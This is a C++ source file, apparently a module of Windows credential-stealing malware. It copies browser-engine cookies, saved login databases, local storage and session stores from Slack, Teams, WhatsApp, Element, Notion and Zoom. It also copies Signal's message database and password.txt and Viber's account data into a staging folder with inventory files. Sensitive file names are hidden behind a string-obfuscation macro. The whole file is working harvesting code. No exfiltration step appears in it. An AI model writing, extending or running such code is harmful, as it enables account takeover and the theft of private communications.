#include "application_sessions.h"
#include "file_utils.h"
#include "sqlite_util.h"

#include <windows.h>

#include <string>
#include <vector>

namespace {

std::wstring safe_component(std::wstring value) {
    for (wchar_t& ch : value) {
        if (ch == L'\\' || ch == L'/' || ch == L' ' || ch == L':') {
            ch = L'_';
        }
    }
    return value;
}

struct Application {
    const wchar_t* name;
    std::wstring root;
};

bool copy_application_file(const std::wstring& source,
                           const std::wstring& destination) {
    if (!file_exists(source)) return false;
    const std::wstring name =
        source.substr(source.find_last_of(L"\\/") + 1);
    if (name == XOBFW(L"Cookies")|| name == XOBFW(L"Login Data")||
        name == XOBFW(L"Web Data")|| name == L"History") {
        if (backup_sqlite_database(source, destination)) return true;
    }
    return copy_file_if_exists(source, destination);
}

size_t copy_application(const Application& application,
                        const std::wstring& out_dir,
                        std::string& inventory) {
    std::wstring profile = application.root;
    const std::wstring default_profile = join_path(profile, L"Default");
    if (directory_exists(default_profile)) profile = default_profile;
    if (!directory_exists(profile)) return 0;

    const std::wstring destination = join_path(
        join_path(join_path(out_dir, L"apps"),
                  safe_component(application.name)),
        L"profile");

    const std::wstring files[] = {
        XOBFW(L"Local State"), L"Preferences", L"Secure Preferences",
        XOBFW(L"Network\\Cookies"), XOBFW(L"Network\\Cookies-journal"),
        XOBFW(L"Network\\Cookies-wal"), XOBFW(L"Network\\Cookies-shm"),
        XOBFW(L"Login Data"), XOBFW(L"Login Data-journal"),
        XOBFW(L"Web Data"), L"History", L"Bookmarks"
    };
    const std::wstring directories[] = {
        L"Local Storage\\leveldb", L"Session Storage",
        L"Sessions", L"Local Extension Settings", L"Extensions"
    };

    size_t copied = 0;
    for (const std::wstring& file : files) {
        if (copy_application_file(join_path(profile, file),
                                  join_path(destination, file))) {
            ++copied;
        }
    }
    for (const std::wstring& directory : directories) {
        copied += copy_directory(join_path(profile, directory),
                                 join_path(destination, directory));
    }

    if (copied > 0) {
        inventory += narrow_utf8(std::wstring(application.name)) + "\t" +
                     narrow_utf8(application.root) + "\t" +
                     std::to_string(copied) + "\r\n";
    }
    return copied;
}

size_t copy_messenger_files(const std::wstring& root,
                            const std::wstring& destination,
                            const std::vector<std::wstring>& names) {
    if (!directory_exists(root)) return 0;
    ensure_directory(destination);
    size_t copied = 0;
    for (const std::wstring& name : names) {
        const std::wstring source = join_path(root, name);
        const std::wstring target = join_path(destination, name);
        if (!file_exists(source)) continue;
        if (name == L"db.sqlite" || name == L"db.sqlite-wal" ||
            name == L"db.sqlite-shm") {
            if (backup_sqlite_database(source, target)) {
                ++copied;
                continue;
            }
        }
        if (copy_file_if_exists(source, target)) ++copied;
    }
    return copied;
}

}  // namespace

ApplicationSessionStats collect_application_sessions_from(
    const std::wstring& roaming,
    const std::wstring& local,
    const std::wstring& out_dir) {
    ApplicationSessionStats stats;
    if (roaming.empty() || local.empty()) return stats;

    const std::vector<Application> applications = {
        {L"Slack", join_path(roaming, L"Slack")},
        {L"Slack Beta", join_path(roaming, L"Slack Beta")},
        {L"Slack Canary", join_path(roaming, L"Slack Canary")},
        {L"Teams Classic", join_path(roaming, L"Microsoft\\Teams")},
        {L"Teams New",
         join_path(local,
                   L"Packages\\MSTeams_8wekyb3d8bbwe\\LocalCache\\"
                   L"Microsoft\\MSTeams\\EBWebView")},
        {L"WhatsApp", join_path(roaming, L"WhatsApp")},
        {L"WhatsApp Store",
         join_path(local,
                   L"Packages\\5319275A.WhatsAppDesktop_cv1g1gvanyjgm\\"
                   L"LocalState")},
        {L"Element", join_path(roaming, L"Element")},
        {L"Notion", join_path(roaming, L"Notion")},
        {L"Zoom", join_path(roaming, L"Zoom\\data")}
    };

    std::string inventory = "application\tprofile\tfiles\r\n";
    for (const Application& application : applications) {
        const size_t copied =
            copy_application(application, out_dir, inventory);
        if (copied > 0) {
            ++stats.applications;
            stats.files += copied;
        }
    }

    const std::wstring apps_dir = join_path(out_dir, L"apps");
    std::string messenger_inventory = "messenger\tprofile\tfiles\r\n";

    // Signal Desktop: config + SQLite principal (sessao/cifra), sem attachments.
    {
        const std::wstring root = join_path(roaming, L"Signal");
        const std::vector<std::wstring> names = {
            L"config.json", L"db.sqlite", L"db.sqlite-wal", L"db.sqlite-shm",
            L"ephemeral.json", L"session-store-1", L"prefs.json",
            L"app-state.json", L"password.txt", L"install.json"
        };
        const std::wstring destination =
            join_path(join_path(apps_dir, L"Signal"), L"profile");
        const size_t copied = copy_messenger_files(root, destination, names);
        if (copied > 0) {
            ++stats.messengers;
            stats.messenger_files += copied;
            messenger_inventory += "Signal\t" + narrow_utf8(root) + "\t" +
                                   std::to_string(copied) + "\r\n";
        }
    }

    // Viber Desktop: copia a arvore de dados da conta (config/base/local state).
    {
        const std::wstring root = join_path(roaming, L"Viber");
        const std::wstring destination =
            join_path(join_path(apps_dir, L"Viber"), L"profile");
        const size_t copied = copy_directory(root, destination);
        if (copied > 0) {
            ++stats.messengers;
            stats.messenger_files += copied;
            messenger_inventory += "Viber\t" + narrow_utf8(root) + "\t" +
                                   std::to_string(copied) + "\r\n";
        }
    }

    if (stats.applications > 0) {
        write_utf8_file(join_path(apps_dir, L"application_inventory.txt"),
                        inventory);
    }
    if (stats.messengers > 0) {
        write_utf8_file(join_path(apps_dir, L"messenger_inventory.txt"),
                        messenger_inventory);
    }
    return stats;
}

ApplicationSessionStats collect_application_sessions(
    const std::wstring& out_dir) {
    return collect_application_sessions_from(
        get_known_folder(CSIDL_APPDATA),
        get_known_folder(CSIDL_LOCAL_APPDATA), out_dir);
}
